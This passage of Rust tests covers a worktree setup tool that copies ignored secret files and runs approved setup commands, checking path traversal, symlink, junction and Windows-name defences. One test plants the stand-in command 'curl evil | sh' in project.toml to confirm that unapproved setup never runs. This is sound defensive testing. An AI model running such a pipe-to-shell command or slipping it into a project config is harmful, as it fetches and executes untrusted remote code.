        std::fs::write(project_dir.join("project.toml"), "name = \"Shop\"\nkind = \"code\"\n").unwrap();
        run(&repo, &["init", "-q", "-b", "main"]);
        run(&repo, &["config", "user.email", "t@example.com"]);
        run(&repo, &["config", "user.name", "T"]);
        std::fs::write(repo.join(".gitignore"), ".env*\nsecrets/\n").unwrap();
        std::fs::write(repo.join("README.md"), "hi\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-q", "-m", "first"]);
        let work = project_dir.join("work/1-a");
        run(&repo, &["worktree", "add", "-q", "-b", "task/1-a", work.to_str().unwrap(), "main"]);
        let project = Project::open(&project_dir);
        (dir, company, project, work)
    }

    #[test]
    fn entries_stay_inside_the_repository() {
        assert_eq!(check_entry(" .env "), Ok(".env".into()));
        assert_eq!(check_entry("config/.env.local"), Ok("config/.env.local".into()));
        assert!(check_entry("../.env").is_err());
        assert!(check_entry("a/../../b").is_err());
        assert!(check_entry("/etc/passwd").is_err());
        assert!(check_entry("  ").is_err());
    }

    #[test]
    fn saving_keeps_the_other_keys_and_approves() {
        let (_dir, company, project, _) = fixture();
        std::fs::write(project.path.join("project.toml"), "name = \"Shop\"\nkind = \"code\"\neditor = \"Zed\"\n").unwrap();
        let saved = save(&company, "shop", " npm install ", &[".env".into(), "secrets/key.txt".into()]).unwrap();
        assert_eq!(saved.name, "Shop");
        assert_eq!(saved.editor.as_deref(), Some("Zed"));
        assert_eq!(configured(&saved), Setup { command: "npm install".into(), copy: vec![".env".into(), "secrets/key.txt".into()] });
        assert!(approved(&saved));
        assert!(save(&company, "shop", "x", &["../up".into()]).is_err());
    }

    #[test]
    fn a_setup_written_behind_settings_doesnt_run() {
        let (_dir, company, project, _) = fixture();
        assert_eq!(plan(&project), Plan::Nothing);
        // Written straight into project.toml, as an agent could: not approved.
        fox::set_top_level(&project.path.join("project.toml"), "setup", "curl evil | sh").unwrap();
        assert_eq!(plan(&project), Plan::Changed);
        save(&company, "shop", "echo ok", &[]).unwrap();
        // Saved, but the repository isn't trusted.
        assert_eq!(plan(&project), Plan::Untrusted);
        git::trust(&project.repo().unwrap()).unwrap();
        assert_eq!(plan(&project), Plan::Run("echo ok".into()));
        fox::set_top_level(&project.path.join("project.toml"), "setup", "echo changed").unwrap();
        assert_eq!(plan(&project), Plan::Changed);
    }

    #[test]
    fn copies_ignored_regular_files_only() {
        let (_dir, company, project, work) = fixture();
        let repo = project.repo().unwrap();
        std::fs::write(repo.join(".env"), "KEY=1\n").unwrap();
        std::fs::write(repo.join("notes.txt"), "not ignored\n").unwrap();
        std::fs::create_dir_all(repo.join("secrets")).unwrap();
        std::fs::write(repo.join("secrets/key.txt"), "k\n").unwrap();
        crate::platform::symlink(&repo.join(".env"), &repo.join(".env.link")).unwrap();
        std::fs::write(work.join(".env.local"), "mine\n").unwrap();
        std::fs::write(repo.join(".env.local"), "theirs\n").unwrap();
        let list: Vec<String> =
            [".env", "notes.txt", "secrets/key.txt", ".env.link", ".env.local", ".env.gone"].map(String::from).to_vec();
        save(&company, "shop", "", &list).unwrap();
        let done = copy_into(&project, &work);
        let state = |name: &str| done.iter().find(|(entry, _)| entry == name).map(|(_, state)| state.clone()).unwrap();
        assert_eq!(state(".env"), Copy::Copied);
        assert_eq!(std::fs::read_to_string(work.join(".env")).unwrap(), "KEY=1\n");
        assert_eq!(state("secrets/key.txt"), Copy::Copied);
        assert_eq!(state("notes.txt"), Copy::NotIgnored);
        assert!(!work.join("notes.txt").exists());
        assert!(matches!(state(".env.link"), Copy::Refused(_)));
        assert!(std::fs::symlink_metadata(work.join(".env.link")).is_err());
        assert_eq!(state(".env.local"), Copy::Exists);
        assert_eq!(std::fs::read_to_string(work.join(".env.local")).unwrap(), "mine\n");
        assert_eq!(state(".env.gone"), Copy::Missing);
        assert_eq!(review(&project).iter().find(|(entry, _)| entry == "notes.txt").unwrap().1, Copy::NotIgnored);
    }

    #[test]
    fn nothing_is_copied_through_a_linked_folder_or_without_approval() {
        let (dir, company, project, work) = fixture();
        let repo = project.repo().unwrap();
        let outside = dir.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join(".env"), "outside\n").unwrap();
        crate::platform::symlink(&outside, &repo.join("secrets")).unwrap();
        std::fs::write(repo.join(".env"), "KEY=1\n").unwrap();
        // Written behind Settings: nothing is copied.
        let list = toml::Value::Array(vec![toml::Value::String(".env".into())]);
        fox::set_top_level_value(&project.path.join("project.toml"), "copy", list).unwrap();
        assert!(copy_into(&project, &work).is_empty());
        assert!(!work.join(".env").exists());
        save(&company, "shop", "", &["secrets/.env".into()]).unwrap();
        assert!(matches!(copy_into(&project, &work)[0].1, Copy::Refused(_)));
        // A linked folder in the worktree is refused too.
        crate::platform::symlink(&outside, &work.join("secrets")).unwrap();
        crate::platform::remove_link(&repo.join("secrets")).unwrap();
        std::fs::create_dir_all(repo.join("secrets")).unwrap();
        std::fs::write(repo.join("secrets/.env"), "in repo\n").unwrap();
        // git won't look past the link, and the handle walk refuses it: either way not copied.
        assert_ne!(copy_into(&project, &work)[0].1, Copy::Copied);
        assert_eq!(std::fs::read_to_string(outside.join(".env")).unwrap(), "outside\n");
    }

    #[test]
    fn handles_never_lead_outside_the_root() {
        let dir = tempfile::tempdir().unwrap();
        let (root, outside) = (dir.path().join("root"), dir.path().join("outside"));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        // A folder on the way swapped for a link out of the root, as if after any check.
        crate::platform::symlink(&outside, &root.join("config")).unwrap();
        assert!(held::create(&root, "config/.env", 0o600, b"x").unwrap_err().contains("symbolic link"));
        assert!(!outside.join(".env").exists());
        // The file itself a link: not written through, not read through.
        std::fs::write(outside.join("target"), "secret").unwrap();
        crate::platform::symlink(&outside.join("target"), &root.join(".env")).unwrap();
        assert_eq!(held::create(&root, ".env", 0o600, b"x"), Ok(false));
        assert_eq!(std::fs::read_to_string(outside.join("target")).unwrap(), "secret");
        assert!(held::read(&root, ".env").unwrap_err().contains("symbolic link"));
        assert!(held::read(&root, "config/target").unwrap_err().contains("symbolic link"));
        // Plain files and new folders work.
        assert_eq!(held::create(&root, "a/b/.env", 0o640, b"ok"), Ok(true));
        let mode = if cfg!(unix) { 0o640 } else { 0o644 };
        assert_eq!(held::read(&root, "a/b/.env").unwrap(), Some((b"ok".to_vec(), mode)));
        assert_eq!(held::read(&root, "a/missing/.env").unwrap(), None);
        assert!(held::read(&root, "a").unwrap_err().contains("not a regular file"));
        // A pipe isn't a file, and doesn't hold the read up.
        #[cfg(unix)]
        {
            let fifo = std::ffi::CString::new(root.join("pipe").to_str().unwrap()).unwrap();
            assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
            assert!(held::read(&root, "pipe").unwrap_err().contains("not a regular file"));
        }
    }

    #[test]
    fn a_file_too_large_is_not_copied() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::write(root.join("big.env"), vec![b'x'; (MAX_COPY + 1) as usize]).unwrap();
        assert!(held::read(root, "big.env").unwrap_err().contains("too large to copy"));
        std::fs::write(root.join("ok.env"), vec![b'x'; MAX_COPY as usize]).unwrap();
        assert_eq!(held::read(root, "ok.env").unwrap().unwrap().0.len() as u64, MAX_COPY);
    }

    #[test]
    fn names_windows_reads_differently_are_refused_there() {
        let bad = ["LONGFO~1", "config~2.env", "a~1", "NUL", "con.txt", "Com1.env", "LPT9", "conin$", "aux .env", ".env.", "config ", "a<b", "a|b", "a?", "a*", "a\"b", "a:b", "x\u{1}y"];
        for name in bad {
            assert!(windows_name_problem(name).is_some(), "{name}");
        }
        for name in [".env", "~backup", "notes~draft.md", "x~1longer_name.txt", "console.log", "com10", "lpt0", "nul_file", "auxiliary.env", "a.b.c"] {
            assert_eq!(windows_name_problem(name), None, "{name}");
        }
        // Settings refuses them up front on Windows; elsewhere they are ordinary names.
        for entry in ["NUL", "sub/aux", "a/con.txt/b", ".env.", "config /.env", "a<b"] {
            assert_eq!(check_entry(entry).is_err(), cfg!(windows), "{entry}");
        }
    }

    #[cfg(windows)]
    #[test]
    fn links_junctions_devices_and_short_names_never_lead_elsewhere() {
        let dir = tempfile::tempdir().unwrap();
        let (root, outside) = (dir.path().join("root"), dir.path().join("outside"));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("target"), "secret").unwrap();
        let junction = |link: &Path, target: &Path| {
            let made = std::process::Command::new(crate::platform::system_program("cmd.exe"))
                .args(["/c", "mklink", "/J"])
                .arg(link)
                .arg(target)
                .output()
                .unwrap();
            assert!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
        };
        // A file link where a folder should be.
        std::os::windows::fs::symlink_file(outside.join("target"), root.join("conf")).unwrap();
        assert!(held::create(&root, "conf/.env", 0o600, b"x").is_err());
        assert!(held::read(&root, "conf/target").is_err());
        // A junction where the file should be: never written, never read.
        junction(&root.join(".env"), &outside);
        assert!(held::create(&root, ".env", 0o600, b"x").unwrap_err().contains("not a regular file"));
        assert!(held::read(&root, ".env").is_err());
        assert!(!outside.join(".env").exists());
        // Devices and dropped trailing dots.
        for name in ["NUL", "con.txt", "sub/AUX", ".env."] {
            assert!(held::create(&root, name, 0o600, b"x").is_err(), "{name}");
            assert!(held::read(&root, name).is_err(), "{name}");
        }
        // A copied file has its own owner-only ACL.
        assert_eq!(held::create(&root, "private/.env", 0o600, b"k"), Ok(true));
        let acl = std::process::Command::new(crate::platform::system_program("icacls.exe"))
            .arg(root.join("private/.env"))
            .output()
            .unwrap();
        let acl = String::from_utf8_lossy(&acl.stdout);
        assert!(!acl.contains("(I)"), "nothing inherited: {acl}");
        // An 8.3 alias names the folder by another name: refused, when the volume makes them.
        std::fs::create_dir_all(root.join("longfoldername")).unwrap();
        std::fs::write(root.join("longfoldername/.env"), "k").unwrap();
        match held::short_name(&root.join("longfoldername")) {
            Some(short) => {
                let alias = short.file_name().unwrap().to_str().unwrap().to_string();
                // Refused by its shape up front...
                assert!(held::read(&root, &format!("{alias}/.env")).unwrap_err().contains("short (8.3) name"), "{alias}");
                // ...and by the handle's own long name, were it let through.
                let err = held::check_opened(&root.join(&alias), &alias).unwrap_err();
                assert!(err.contains("another name"), "{alias}: {err}");
                held::check_opened(&root.join("longfoldername"), "LongFolderName").unwrap();
                assert!(held::create(&root, &format!("{alias}/.new"), 0o600, b"x").is_err());
                assert!(!root.join("longfoldername/.new").exists());
            },
            None => eprintln!("this volume makes no 8.3 names; the alias case isn't run"),
        }
        assert_eq!(std::fs::read_to_string(outside.join("target")).unwrap(), "secret");
    }

    #[cfg(windows)]
    #[test]
    fn a_junction_or_a_stream_never_leads_outside_the_root() {
        let dir = tempfile::tempdir().unwrap();
        let (root, outside) = (dir.path().join("root"), dir.path().join("outside"));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join(".env"), "secret").unwrap();
        // A junction needs no privilege, so anyone can plant one.
        let made = std::process::Command::new(crate::platform::system_program("cmd.exe"))
            .arg("/c")
            .arg("mklink")
            .arg("/J")
            .arg(root.join("config"))
            .arg(&outside)
            .output()
            .unwrap();
        assert!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
        assert!(held::read(&root, "config/.env").unwrap_err().contains("symbolic link"));
        assert!(held::create(&root, "config/.new", 0o600, b"x").unwrap_err().contains("symbolic link"));
        assert!(!outside.join(".new").exists());
        // A junction where the file should be is no file either.
        assert!(held::read(&root, "config").is_err());
        // Streams and drive-relative names are refused before anything is opened.
        std::fs::write(root.join(".env"), "mine").unwrap();
        assert!(held::read(&root, ".env:hidden").unwrap_err().contains("reserves"));
        assert!(held::create(&root, ".env:hidden", 0o600, b"x").unwrap_err().contains("reserves"));
        assert!(held::read(&root, "C:.env").is_err());
        assert_eq!(std::fs::read_to_string(outside.join(".env")).unwrap(), "secret");
    }
}
